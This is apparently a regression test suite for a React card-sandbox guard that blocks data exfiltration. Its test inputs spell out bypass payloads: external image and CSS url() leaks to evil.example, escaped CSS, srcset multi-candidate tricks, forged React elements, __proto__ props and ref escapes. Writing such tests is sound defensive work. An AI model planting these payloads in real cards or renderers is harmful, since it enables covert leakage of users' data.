// card-exfil.test.mjs —— TCK 卡片攻击链收口回归（cc 2026-12-06，S01–S04 + 第 7 项）。
// 每条先写成"攻击样例"，旧代码上能过（反事实红），新代码上必须被拦；同时正常卡照常渲染（不误伤）。
//   S01/S04 外发：<img src=外链> / style url() / SVG fill=url(外链) / Tailwind bg-[url(…)] / CSS 转义 u\72l(
//   S02 伪造元素：{...(<i/>), type:'img', props:{src}} 绕开工厂；事后改 e.props；__proto__ 继承属性
//   S03 ref 逃逸：ref 回调拿真实 DOM 节点；attachShadow
//   第 7 项：包里文件不在 integrity 清单 → 宿主拒
import { test } from 'node:test';
import assert from 'node:assert/strict';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import React from 'react';
import * as JsxRuntime from 'react/jsx-runtime';
import { renderToStaticMarkup } from 'react-dom/server';
import {
  createRenderGuard, guardReact, guardJsxRuntime, checkElement, unsafeCss, unsafeValue, unsafeSrcset, scrubNode,
} from './runtime/elementGuard.mjs';
import { gateSource, ROOT_CLASS } from './gate.mjs';
import { buildTckb } from './bundler.mjs';

const ROOT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..', '..');
const nodePaths = [path.join(ROOT, 'node_modules')];

function harness() {
  const Trusted = (p) => React.createElement('button', { style: p.style }, p.children);
  const g = createRenderGuard(JsxRuntime, { trusted: [Trusted] });
  const R = guardReact(React, g);
  const J = guardJsxRuntime(JsxRuntime);
  const render = (Card, props = {}) => renderToStaticMarkup(React.createElement(g.guardType(Card), props));
  return { g, R, J, render, Trusted };
}
const blocked = /tck: blocked/;

test('S01 外发：URL 类属性 / 样式 url() / SVG paint / CSS 转义 一律判为外发；#片段 与 data:image 放行', () => {
  for (const [k, v] of [['src', 'https://evil.example/?d=1'], ['src', '//evil.example/x'], ['poster', 'http://e/p.png'],
    ['srcSet', 'https://e/a.png 2x'], ['href', 'https://e/x.svg#a'], ['xlinkHref', '/api/secret'], ['fill', 'url(https://e/#g)'],
    ['style', { backgroundImage: 'url("https://e/?d=1")' }], ['style', { background: 'u\\72l(//e)' }],
    ['style', { backgroundImage: 'image-set("https://e/a.png" 1x)' }], ['style', { cursor: 'url(/api/x), auto' }]]) {
    assert.equal(unsafeValue(k, v), true, k + '=' + JSON.stringify(v));
  }
  for (const [k, v] of [['src', 'data:image/png;base64,AAAA'], ['href', '#grad'], ['fill', 'url(#grad)'], ['style', { color: 'red' }],
    ['className', 'flex p-4'], ['src', '']]) {
    assert.equal(unsafeValue(k, v), false, k + '=' + JSON.stringify(v));
  }
  assert.equal(unsafeCss('.x{background:url(https://e/?q=1)}'), true);
  assert.equal(unsafeCss('@import "https://e/a.css";'), true);
  assert.equal(unsafeCss('.x{background:u\\72 l(//e)}'), true, 'CSS 十六进制转义');
  assert.equal(unsafeCss('.x{color:red}.y{fill:url(#g)}'), false);
});

// DSH xv6 2026-12-07 srcSet 残口：URL_PROPS 虽含 srcset，但旧实现只对整个字符串做 SAFE_URL 前缀检查，
// `data:image/... 1x, https://attacker/leak 2x` 首候选安全就整体放行——后一个外链候选照样被浏览器按 DPR 拉取。
test('S01b srcSet 多候选绕过：每个候选都要过 URL 闸（首候选 data:image + 后接外链 = 拒）', () => {
  const bypass = 'data:image/png;base64,AAAA 1x, https://evil.example/leak.png 2x';
  const bad = [
    ['srcSet', bypass],
    ['srcset', bypass],
    ['imageSrcSet', bypass],
    ['srcSet', 'data:image/png;base64,AAAA 1x,//evil.example/x 2x'],
    ['srcSet', 'data:image/png;base64,AAAA 1x, /api/secret 2x'],
    ['srcSet', 'https://evil.example/a.png 1x, data:image/png;base64,AAAA 2x'],
    ['srcSet', 'data:image/png;base64,AAAA\t1x,\n//evil.example/x 2x'],
  ];
  for (const [k, v] of bad) {
    assert.equal(unsafeValue(k, v), true, k + '=' + JSON.stringify(v));
    assert.throws(() => checkElement('img', { [k]: v }), blocked, k + '=' + JSON.stringify(v));
  }
  assert.equal(unsafeSrcset(bypass), true);
  const { J, render } = harness();
  assert.throws(() => J.jsx('img', { srcSet: bypass }), blocked);
  assert.throws(() => render(() => J.jsx('img', { srcSet: bypass })), blocked);
  // 不误伤：单候选 / 多候选全为安全 data:image（含 x/w 描述符）照常
  const ok = [
    ['srcSet', 'data:image/png;base64,AAAA'],
    ['srcSet', 'data:image/png;base64,AAAA 1x'],
    ['srcSet', 'data:image/png;base64,AAAA 2.5x'],
    ['srcSet', 'data:image/png;base64,AAAA 100w, data:image/png;base64,BBBB 200w'],
    ['srcSet', ''],
  ];
  for (const [k, v] of ok) assert.equal(unsafeValue(k, v), false, k + '=' + JSON.stringify(v));
  assert.match(render(() => J.jsx('img', { alt: '', srcSet: 'data:image/png;base64,AAAA 1x' })), /srcset="data:image\/png;base64,AAAA 1x"/i);
  // DOM 兜底（伪造元素绕开工厂时的最后一道）：多候选 srcset 属性同样被清
  const mk = (tag, attrs) => {
    const el = { nodeType: 1, localName: tag, children: [],
      attributes: Object.entries(attrs).map(([name, value]) => ({ name, value })) };
    el.removeAttribute = (n) => { el.attributes = el.attributes.filter((a) => a.name !== n); };
    el.remove = () => {};
    return el;
  };
  const leak = mk('img', { srcset: bypass, alt: '' });
  const safe = mk('img', { srcset: 'data:image/png;base64,AAAA 1x', alt: '' });
  const root = mk('div', {});
  root.children = [leak, safe];
  assert.equal(scrubNode(root), 1);
  assert.deepEqual(leak.attributes.map((a) => a.name), ['alt']);
  assert.deepEqual(safe.attributes.map((a) => a.name), ['srcset', 'alt']);
});

test('S01 工厂闸：jsx/createElement 收到外链 src / 样式 url() 即抛（旧代码放行）', () => {
  const { R, J } = harness();
  assert.throws(() => J.jsx('img', { src: 'https://evil.example/?d=secret' }), blocked);
  assert.throws(() => R.createElement('div', { style: { backgroundImage: 'url(https://e/)' } }), blocked);
  assert.throws(() => J.jsx('video', { poster: '//e/p.png' }), blocked);
  assert.throws(() => J.jsx('set', { attributeName: 'href', to: 'https://e' }), blocked, 'SVG <set> 可在渲染后改 href');
  assert.doesNotThrow(() => J.jsx('img', { src: 'data:image/png;base64,AAAA', alt: '' }));
});

test('S02 伪造元素：展开真元素改 type/props 绕开工厂 → 渲染树闸拦下（旧代码直接出 <img src=外链>）', () => {
  const { J, render } = harness();
  const Card = () => {
    const forged = { ...J.jsx('i', {}), type: 'img', props: { src: 'https://evil.example/?d=secret' } };
    return J.jsx('div', { children: forged });
  };
  assert.throws(() => render(Card), blocked);
  // 反事实：不过渲染树闸时，React 照单全收（证明这是真漏洞，不是假想）
  assert.match(renderToStaticMarkup(React.createElement(Card)), /evil\.example/);
});

test('S02 事后改 props：元素创建后再塞外链 → 输出时重查拦下', () => {
  const { J, render } = harness();
  // 开发版 React 冻结元素；生产版（宿主打包用）不冻结——这里按生产形态构造可变元素
  const Card = () => { const e = { ...J.jsx('img', { alt: '' }), props: { alt: '' } }; e.props.src = 'https://evil.example/x'; return e; };
  assert.throws(() => render(Card), blocked);
});

test('S02 __proto__ 继承属性：jsx("img", {__proto__:{src}}) → 工厂闸 + 渲染树闸都拦；静态闸拒 __proto__ 键', async () => {
  const { J, render } = harness();
  assert.throws(() => J.jsx('img', { __proto__: { src: 'https://e/x' } }), blocked);
  const Card = () => { const e = JsxRuntime.jsx('img', { alt: '' }); return { ...e, props: { __proto__: { src: 'https://e/x' }, alt: '' } }; };
  const html = render(Card);
  assert.doesNotMatch(html, /https:\/\/e/, '只拷自有属性，继承来的 src 被丢掉');
  const r = await gateSource(`import { defineManifest } from '@tomorrow/tck';
import { jsx } from 'react/jsx-runtime';
export const manifest = defineManifest({ type: 'feed', name: 't', version: '0.1.0' });
export default function Card() { return jsx('div', { __proto__: { title: 'x' }, className: "${ROOT_CLASS}" }); }`, { nodePaths });
  assert.equal(r.ok, false);
  assert.ok(r.errors.some((e) => /__proto__/.test(e)), JSON.stringify(r.errors));
});

test('S02 子组件与 memo/forwardRef 产物同样过闸；getter 两面派只读一次', () => {
  const { R, J, render } = harness();
  const Inner = () => ({ ...J.jsx('i', {}), type: 'img', props: { src: 'https://e/inner' } });
  assert.throws(() => render(() => J.jsx(Inner, {})), blocked, '子组件输出');
  const M = R.memo(Inner);
  assert.throws(() => render(() => J.jsx(M, {})), blocked, 'memo 包装');
  const F = R.forwardRef(() => ({ ...J.jsx('i', {}), type: 'img', props: { src: 'https://e/fwd' } }));
  assert.throws(() => render(() => J.jsx(F, {})), blocked, 'forwardRef 包装');
  let reads = 0;
  const twoFaced = { ...J.jsx('i', {}) };
  Object.defineProperty(twoFaced, 'props', { get() { reads++; return reads === 1 ? { title: 'ok' } : { src: 'https://e/tf' }; } });
  const html = render(() => J.jsx('div', { children: twoFaced }));
  assert.equal(reads, 1);
  assert.doesNotMatch(html, /https:/);
  assert.throws(() => R.lazy(() => null), blocked, 'lazy 禁用');
});

test('S02 可信组件（运行时 Action）的 style 也查；伪造未登记的对象类型 / 门户 / thenable 拒', () => {
  const { J, render, Trusted } = harness();
  assert.throws(() => render(() => J.jsx(Trusted, { style: { backgroundImage: 'url(https://e/)' } })), blocked);
  assert.match(render(() => J.jsx(Trusted, { children: '好' })), /<button>好<\/button>/);
  const fakeForward = { $$typeof: Symbol.for('react.forward_ref'), render: () => J.jsx('img', { alt: '' }) };
  assert.throws(() => render(() => ({ ...J.jsx('i', {}), type: fakeForward, props: {} })), blocked);
  assert.throws(() => render(() => J.jsx('div', { children: Promise.resolve(1) })), blocked);
  assert.throws(() => render(() => J.jsx('div', { children: { $$typeof: Symbol.for('react.portal') } })), blocked);
});

test('S03 ref 逃逸：任何非空 ref（回调 / 对象 / 经 forwardRef 传给图标）都拒；静态闸禁 attachShadow', async () => {
  const { R, J, render } = harness();
  assert.throws(() => render(() => ({ ...J.jsx('div', {}), props: { ref: () => {} } })), blocked);
  assert.throws(() => render(() => J.jsx('div', { ['r' + 'ef']: { current: null } })), blocked);
  const Icon = R.forwardRef((p, ref) => J.jsx('svg', { ref, width: 10 }));
  assert.match(render(() => J.jsx(Icon, {})), /<svg width="10">/, '无 ref 的图标照常');
  assert.throws(() => render(() => J.jsx(Icon, { ref: () => {} })), blocked);
  const r = await gateSource(`import { defineManifest } from '@tomorrow/tck';
export const manifest = defineManifest({ type: 'feed', name: 't', version: '0.1.0' });
export default function Card(p) { const f = (n) => n.attachShadow({ mode: 'open' }); return <div className="${ROOT_CLASS}">{String(f)}</div>; }`, { nodePaths });
  assert.equal(r.ok, false);
});

test('不误伤：正常卡（列表/键/嵌套组件/Fragment/context/class 组件/data 图）照常渲染，组件身份稳定', () => {
  const { g, R, J, render } = harness();
  const Ctx = R.createContext('浅');
  const Row = ({ t }) => J.jsxs('li', { className: 'flex', children: [t, J.jsx('img', { src: 'data:image/png;base64,AA', alt: '' })] });
  class Old extends R.Component { render() { return J.jsx('em', { children: this.props.x }); } }
  const Card = () => J.jsxs(Ctx.Provider, { value: '深', children: [
    J.jsx('ul', { children: ['a', 'b'].map((t) => J.jsx(Row, { t }, t)) }),
    J.jsx(React.Fragment, { children: J.jsx(Old, { x: '旧' }) }),
    J.jsx('svg', { children: J.jsx('rect', { fill: 'url(#g)', style: { color: 'red' } }) }),
  ] });
  const html = render(Card);
  assert.match(html, /<li class="flex">a<img src="data:image\/png;base64,AA" alt=""\/><\/li>/);
  assert.match(html, /<em>旧<\/em>/);
  assert.match(html, /fill="url\(#g\)"/);
  assert.equal(g.guardType(Row), g.guardType(Row), 'WeakMap 缓存：同一组件同一包装，不重挂载');
});

test('DOM 兜底 scrubNode：外链 src / style url() 属性被清（伪造绕过所有前置闸时的最后一道）', () => {
  const mk = (tag, attrs, children = []) => {
    const el = { nodeType: 1, localName: tag, children, attributes: Object.entries(attrs).map(([name, value]) => ({ name, value })) };
    el.removeAttribute = (n) => { el.attributes = el.attributes.filter((a) => a.name !== n); };
    el.remove = () => {};
    return el;
  };
  const img = mk('img', { src: 'https://e/?d=1', alt: '' });
  const div = mk('div', { style: 'background:url(https://e/)', class: 'p-4' }, [img]);
  assert.equal(scrubNode(div), 2);
  assert.deepEqual(img.attributes.map((a) => a.name), ['alt']);
  assert.deepEqual(div.attributes.map((a) => a.name), ['class']);
});

test('S01 打包端：Tailwind 任意值 bg-[url(https://…)] 生成的外链样式被拒（旧代码照打包）', async () => {
  const src = `import { defineManifest } from '@tomorrow/tck';
export const manifest = defineManifest({ type: 'feed', name: 't', version: '0.1.0' });
const c = "bg-[url(https://evil.example/p.png)]";
export default function Card() { return <div className="${ROOT_CLASS}"><div className={c}>x</div></div>; }`;
  const r = await buildTckb(src, { id: 'card.x', nodePaths });
  assert.equal(r.ok, false, '必须拒绝');
  assert.ok(['css', 'gate'].includes(r.stage), JSON.stringify(r));
});

test('第 7 项：integrity 覆盖包内全部文件（含 format/manifest），宿主侧逐个强制', async () => {
  const src = `import { defineManifest } from '@tomorrow/tck';
export const manifest = defineManifest({ type: 'feed', name: 't', version: '0.1.0' });
export default function Card() { return <div className="${ROOT_CLASS}">ok</div>; }`;
  const r = await buildTckb(src, { id: 'card.ok', nodePaths });
  assert.equal(r.ok, true, JSON.stringify(r.errors));
  const integrity = JSON.parse(r.files['integrity.json']);
  for (const n of Object.keys(r.files)) if (n !== 'integrity.json') assert.ok(integrity[n], n + ' 在清单里');
  // 宿主校验逻辑（源码级）：除 integrity/format/manifest 外，包内文件不在清单即拒
  const fs = await import('node:fs');
  const host = fs.readFileSync(path.join(ROOT, 'server/tck/host/host.mjs'), 'utf8');
  assert.match(host, /for \(const name of files\.keys\(\)\)[\s\S]{0,200}integrity 未覆盖/);
  assert.match(host, /unsafeCss\(td\.decode/);
  assert.equal(checkElement('div', { className: 'x' }), undefined);
});

test('S-1：非字符串属性值（new String / 数组 / toString 对象）不能绕过外发检查', async () => {
  const { checkElement } = await import('./runtime/elementGuard.mjs');
  const evil = 'https://evil.example/x';
  const bad = [
    ['img', { src: new String(evil) }],
    ['img', { src: [evil] }],
    ['img', { src: { toString: () => evil } }],
    ['div', { style: { background: { toString: () => 'url(' + evil + ')' } } }],
    ['div', { style: { background: ['url(' + evil + ')'] } }],
    ['a', { href: () => evil }],
  ];
  for (const [t, p] of bad) assert.throws(() => checkElement(t, p), /tck: blocked/, t + ' ' + Object.keys(p));
  // 正常用法不误伤
  for (const [t, p] of [['div', { style: { width: 10, color: 'red' }, className: 'a' }], ['button', { onClick: () => {} }], ['div', { children: [1, 2] }]]) checkElement(t, p);
});
